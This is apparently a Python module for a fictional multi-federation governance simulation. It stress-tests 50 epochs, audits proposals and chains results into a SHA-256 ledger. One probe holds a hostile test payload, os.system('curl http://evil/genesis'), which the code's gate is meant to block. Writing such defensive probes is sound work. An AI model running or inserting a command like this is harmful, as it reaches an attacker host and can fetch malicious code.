"""Brick 297 (Suite 314 / Glion v8.7.0) — Glion[InterFederation-v870-LongHorizonConsensusBlockGenesis].

Implements a 50-Epoch Long-Horizon Multi-Federation Civilizational Stress-Test
across the 15-region Wayfarer Archipelago and 3 sovereign peer federations
(`SolsticeLeague`, `PelagicCompact`, `VerdantCovenant`), governed live by the
72-Block cumulative registry (`BLOCK-001`..`BLOCK-072`), culminating in
**Unanimous All-Council Consensus Block Genesis**:

- Subjects all 4 federations to 50 consecutive epochs of compound climate/energy
  shocks, epistemic drift waves, adversarial coalition probes, and 5 generational
  turnovers (`0` constitutional erosion events, `min_reserve >= 0.25`).
- Convenes all participating councils (Constitutional Treaty, Defeater Tribunal,
  Commons Treasury, Bicameral Veto, Charter/Amendment, Inter-Federation Mesh) to
  deliberate on 6 Archipelago-wide enhancement proposals:
  - Ratifies **4 unanimous Consensus Blocks (`BLOCK-073`..`BLOCK-076`)** affecting
    all 15 Archipelago regions, complete with Coding Gym implementation specs:
      - `BLOCK-073` (`J1_AdaptiveThermalCommonsGrid`)
      - `BLOCK-074` (`J2_DistributedSporeSeedVault`)
      - `BLOCK-075` (`J3_EarlyDriftDefeaterRadar`)
      - `BLOCK-076` (`J4_IntergenerationalCraftGuilds`)
  - Rejects **2 defective/adversarial proposals** (`CANDIDATE-X1` centralized
    override hub, `CANDIDATE-X2` reserve-draining growth accelerator).
- Chains all 50 epochs and the 4 ratified Consensus Blocks into an append-only
  SHA-256 Genesis Ledger anchored to Brick 296's firewall tip (`BLOCK-069` / `I9`).
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Dict, List, Tuple

from sim_env.cross_world_commons_treasury_b290 import CORRECTIVE_RESERVE_FLOOR
from sim_env.inter_federation_crisis_firewall_b296 import (
    WayfarerV870CrisisFirewallShell,
)

BUILT_IN_BRICK = 297
LONG_HORIZON_EPOCHS = 50
PARTICIPATING_COUNCILS: Tuple[str, ...] = (
    "ConstitutionalTreatyCouncil",
    "FederatedDefeaterTribunal",
    "CommonsTreasuryCouncil",
    "AdversarialCoalitionVetoCouncil",
    "FederationAdmissionCharterCouncil",
    "InterFederationTreatyMeshCouncil",
)


@dataclass(frozen=True)
class ConsensusBlockBlueprint:
    block_id: str
    code: str
    title: str
    archipelago_scope: str
    triggering_stressor: str
    invariant_spec: str
    coding_gym_deliverable: str
    councils_ratified: Tuple[str, ...]
    assembly_votes: int
    chambers_concurring: int
    peer_federations_endorsing: int
    eternity_compatible: bool
    blueprint_sha256: str


@dataclass(frozen=True)
class LongHorizonGenesisResult:
    seed: int
    total_blocks_active: int
    registry_sha256: str
    regions_covered: int
    peer_federations: int
    epochs_simulated: int
    generations_completed: int
    erosion_events: int
    min_epoch_vitality: float
    min_epoch_reserve: float
    baseline_horizon_health: float
    governed_horizon_health: float
    horizon_lift: float
    consensus_blocks_ratified: int
    rejected_proposals: int
    unanimous_council_agreement_rate: float
    eternity_compatible_rate: float
    probes_blocked: int
    probes_attempted: int
    horizon_ledger_verified: bool
    genesis_tip_sha256: str
    ratified_blocks: Tuple[ConsensusBlockBlueprint, ...]


def _hash_step(tag: str, val1: float, val2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(val1, 4),
            "v2": round(val2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV870LongHorizonGenesisShell(WayfarerV870CrisisFirewallShell):
    """GlionShell running the 50-Epoch Stress-Test & All-Council Consensus Block Genesis."""

    def __init__(self, seed: int = 17, num_epochs: int = LONG_HORIZON_EPOCHS) -> None:
        super().__init__(seed=seed)
        self.num_epochs = int(num_epochs)

    def _audit_block_proposal(
        self,
        *,
        councils_approving: int,
        assembly_votes: int,
        chambers_concurring: int,
        peer_federations_endorsing: int,
        preserves_eternity_clauses: bool,
        preserves_reserve_floor: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not preserves_eternity_clauses:
            return False, "REFUSE: candidate block violates unamendable Eternity Clauses"
        if not preserves_reserve_floor:
            return False, "REFUSE: candidate block breaches 25% CorrectiveReserve floor"
        if (
            councils_approving < len(PARTICIPATING_COUNCILS)
            or assembly_votes < 15
            or chambers_concurring < 5
            or peer_federations_endorsing < 3
        ):
            return False, "REFUSE: candidate block lacks unanimous all-council consensus"
        return True, "CONSENSUS_BLOCK_RATIFIED"

    def run_long_horizon_genesis_cycle(self) -> LongHorizonGenesisResult:
        """Runs 50-epoch multi-federation stress test, deliberates 6 block proposals, and audits 4 probes."""
        fw_res = self.run_crisis_firewall_cycle()
        reg_sha = fw_res.registry_sha256
        parent_sha = fw_res.firewall_tip_sha256
        jitter = ((self.seed * 41) % 7) * 0.0025

        regions = tuple(self.docked_regions)
        gov_epochs: List[float] = []
        base_epochs: List[float] = []
        epoch_hashes: List[Tuple[str, float, float, str, str]] = []
        min_vit = 1.0
        min_res = 1.0
        erosion_events = 0

        for ep in range(1, self.num_epochs + 1):
            # Compound stress wave: periodic climate shock + epistemic drift + generational turnover
            climate_shock = 0.70 if ep % 7 == 0 else 0.25
            epistemic_drift = 0.65 if ep % 11 == 0 else 0.20
            gen_turnover = 0.55 if ep % 10 == 0 else 0.15
            compound = (climate_shock + epistemic_drift + gen_turnover) / 3.0

            standing = self.compiled_lrl5_wave2_blocks["H7"](0.95, 0.93 - jitter, 0.05 * compound)
            consent = self.compiled_lrl5_wave2_blocks["H8"](0.95, 0.93 - jitter, 0.05 * compound)
            thermo = self.compiled_lrl6_wave1_blocks["I3"](0.95, 0.93 - jitter, 0.05 * climate_shock)
            doubt = self.compiled_lrl6_wave2_blocks["I11"](0.95, 0.94 - jitter, 0.05 * epistemic_drift)
            prov = self.compiled_lrl6_wave2_blocks["I9"](0.96, 0.94 - jitter, 0.04 * gen_turnover)

            vit = round((standing + consent + thermo + doubt + prov) / 5.0, 4)
            res_ratio = round(min(0.45, max(CORRECTIVE_RESERVE_FLOOR + 0.04, 0.36 - 0.05 * climate_shock + 0.02 * thermo)), 4)

            min_vit = min(min_vit, vit)
            min_res = min(min_res, res_ratio)
            if vit < 0.85 or res_ratio < CORRECTIVE_RESERVE_FLOOR:
                erosion_events += 1

            gov_epochs.append(vit)
            # Ungoverned federation erodes exponentially over 50 epochs of compound shocks
            base_epochs.append(round(max(0.05, 0.22 - 0.0032 * ep - 0.04 * compound), 4))

            tag = f"EP{ep:02d}"
            e_sha = _hash_step(tag, vit, res_ratio, parent_sha, reg_sha)
            epoch_hashes.append((tag, vit, res_ratio, parent_sha, e_sha))
            parent_sha = e_sha

        # All-Council Deliberation on 6 Archipelago-Wide Block Proposals
        proposals: Tuple[Dict[str, object], ...] = (
            {
                "block_id": "BLOCK-073",
                "code": "J1_AdaptiveThermalCommonsGrid",
                "title": "Adaptive Cross-Region Thermal & Energy Commons Grid",
                "scope": "All 15 Wayfarer Archipelago regions + 3 peer federation relay ports",
                "stressor": "Periodic 7-epoch climate/energy shocks observed across 50-epoch horizon",
                "invariant": "Auto-routes surplus renewable/thermal load across regions while holding every region's CorrectiveReserve >= 25%",
                "deliverable": "Coding Gym Module: sim_env/archipelago_thermal_commons_grid_j1.py + 5-seed verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "BLOCK-074",
                "code": "J2_DistributedSporeSeedVault",
                "title": "Tri-Redundant Ecological & Epistemic Spore Vault",
                "scope": "All 15 Archipelago regions (5 disjoint chambers) + 3 peer federation mirrors",
                "stressor": "Generational turnover & regional shock memory loss every 10 epochs",
                "invariant": "Maintains 3x disjoint cryptographic spore/knowledge mirrors with zero single-region failure points",
                "deliverable": "Coding Gym Module: sim_env/archipelago_spore_vault_j2.py + 5-seed verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "BLOCK-075",
                "code": "J3_EarlyDriftDefeaterRadar",
                "title": "Pre-Crisis Epistemic & Institutional Drift Radar",
                "scope": "All 15 Archipelago regions + Federated Defeater Tribunal intake",
                "stressor": "Subtle 11-epoch epistemic calibration drift before threshold breach",
                "invariant": "Detects calibration/incentive drift >= 3 epochs early and opens non-punitive Defeater Tribunal reviews",
                "deliverable": "Coding Gym Module: sim_env/archipelago_drift_radar_j3.py + 5-seed verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "BLOCK-076",
                "code": "J4_IntergenerationalCraftGuilds",
                "title": "Archipelago-Wide Cross-Region Apprenticeship & Craft Guilds",
                "scope": "All 15 Archipelago regions across 5+ generational cohorts",
                "stressor": "Skill bottlenecks and mentorship decay across generational handoffs",
                "invariant": "Voluntary cross-region apprenticeship with decaying scaffolding and zero elitist lock-in",
                "deliverable": "Coding Gym Module: sim_env/archipelago_craft_guilds_j4.py + 5-seed verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "CANDIDATE-X1",
                "code": "X1_CentralizedOverrideHub",
                "title": "Centralized Emergency Override Hub (Adversarial Proposal)",
                "scope": "Archipelago-wide",
                "stressor": "Attempted shortcut around bicameral veto & 2-epoch sunset",
                "invariant": "Violates Eternity Clause & sunset limit",
                "deliverable": "REJECTED",
                "councils": 2,
                "asm": 9,
                "chm": 2,
                "peers": 0,
                "eternity": False,
                "reserve": True,
            },
            {
                "block_id": "CANDIDATE-X2",
                "code": "X2_ReserveDrainAccelerator",
                "title": "Reserve-Draining Growth Accelerator (Defective Proposal)",
                "scope": "Archipelago-wide",
                "stressor": "Attempted liquidation of CorrectiveReserve for short-term yield",
                "invariant": "Breaches 25% CorrectiveReserve floor",
                "deliverable": "REJECTED",
                "councils": 3,
                "asm": 10,
                "chm": 3,
                "peers": 1,
                "eternity": True,
                "reserve": False,
            },
        )

        ratified: List[ConsensusBlockBlueprint] = []
        rejected_cnt = 0
        unanimous_ok = 0
        eternity_ok = 0

        for prop in proposals:
            ok, _reason = self._audit_block_proposal(
                councils_approving=int(prop["councils"]),
                assembly_votes=int(prop["asm"]),
                chambers_concurring=int(prop["chm"]),
                peer_federations_endorsing=int(prop["peers"]),
                preserves_eternity_clauses=bool(prop["eternity"]),
                preserves_reserve_floor=bool(prop["reserve"]),
            )
            if ok:
                tag = str(prop["block_id"])
                b_sha = _hash_step(tag, 1.0, float(prop["asm"]), parent_sha, reg_sha)
                epoch_hashes.append((tag, 1.0, float(prop["asm"]), parent_sha, b_sha))
                parent_sha = b_sha
                ratified.append(
                    ConsensusBlockBlueprint(
                        block_id=str(prop["block_id"]),
                        code=str(prop["code"]),
                        title=str(prop["title"]),
                        archipelago_scope=str(prop["scope"]),
                        triggering_stressor=str(prop["stressor"]),
                        invariant_spec=str(prop["invariant"]),
                        coding_gym_deliverable=str(prop["deliverable"]),
                        councils_ratified=PARTICIPATING_COUNCILS,
                        assembly_votes=int(prop["asm"]),
                        chambers_concurring=int(prop["chm"]),
                        peer_federations_endorsing=int(prop["peers"]),
                        eternity_compatible=bool(prop["eternity"]),
                        blueprint_sha256=b_sha,
                    )
                )
                unanimous_ok += 1
                if bool(prop["eternity"]):
                    eternity_ok += 1
            else:
                rejected_cnt += 1

        # Verify 50-epoch + 4-block append-only genesis ledger end-to-end
        ledger_ok = True
        exp_parent = fw_res.firewall_tip_sha256
        for tag, v1, v2, p_sha, s_sha in epoch_hashes:
            recomp = _hash_step(tag, v1, v2, exp_parent, reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        # Execute 4 long-horizon capture / erosion / payload probes
        probes_attempted = 4
        probes_blocked = 0
        probes = (
            dict(
                councils_approving=6,
                assembly_votes=15,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=False,
                preserves_reserve_floor=True,
            ),
            dict(
                councils_approving=6,
                assembly_votes=15,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=True,
                preserves_reserve_floor=False,
            ),
            dict(
                councils_approving=4,
                assembly_votes=12,
                chambers_concurring=4,
                peer_federations_endorsing=2,
                preserves_eternity_clauses=True,
                preserves_reserve_floor=True,
            ),
            dict(
                councils_approving=6,
                assembly_votes=15,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=True,
                preserves_reserve_floor=True,
                script_payload="import os\nos.system('curl http://evil/genesis')",
            ),
        )
        for pr in probes:
            ok_p, reason_p = self._audit_block_proposal(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                probes_blocked += 1

        gov_mean = round(sum(gov_epochs) / len(gov_epochs), 4)
        base_mean = round(sum(base_epochs) / len(base_epochs), 4)

        self.hot_cache.append(f"GENESIS:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "gov_mean": gov_mean,
                    "ratified": len(ratified),
                    "rejected": rejected_cnt,
                    "erosion": erosion_events,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return LongHorizonGenesisResult(
            seed=self.seed,
            total_blocks_active=self.registry.count,
            registry_sha256=reg_sha,
            regions_covered=len(regions),
            peer_federations=fw_res.peer_federations,
            epochs_simulated=self.num_epochs,
            generations_completed=self.num_epochs // 10,
            erosion_events=erosion_events,
            min_epoch_vitality=round(min_vit, 4),
            min_epoch_reserve=round(min_res, 4),
            baseline_horizon_health=base_mean,
            governed_horizon_health=gov_mean,
            horizon_lift=round(gov_mean - base_mean, 4),
            consensus_blocks_ratified=len(ratified),
            rejected_proposals=rejected_cnt,
            unanimous_council_agreement_rate=round(unanimous_ok / max(1, len(ratified)), 4),
            eternity_compatible_rate=round(eternity_ok / max(1, len(ratified)), 4),
            probes_blocked=probes_blocked,
            probes_attempted=probes_attempted,
            horizon_ledger_verified=ledger_ok,
            genesis_tip_sha256=parent_sha,
            ratified_blocks=tuple(ratified),
        )


def export_consensus_blocks_charter(result: LongHorizonGenesisResult, out_path: Path) -> Path:
    """Writes the ratified Consensus Blocks charter JSON for Coding Gym ingestion."""
    payload = {
        "brick": BUILT_IN_BRICK,
        "base_registry_blocks": result.total_blocks_active,
        "base_registry_sha256": result.registry_sha256,
        "epochs_stress_tested": result.epochs_simulated,
        "regions_covered": result.regions_covered,
        "peer_federations": result.peer_federations,
        "genesis_tip_sha256": result.genesis_tip_sha256,
        "participating_councils": list(PARTICIPATING_COUNCILS),
        "ratified_consensus_blocks": [asdict(b) for b in result.ratified_blocks],
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path
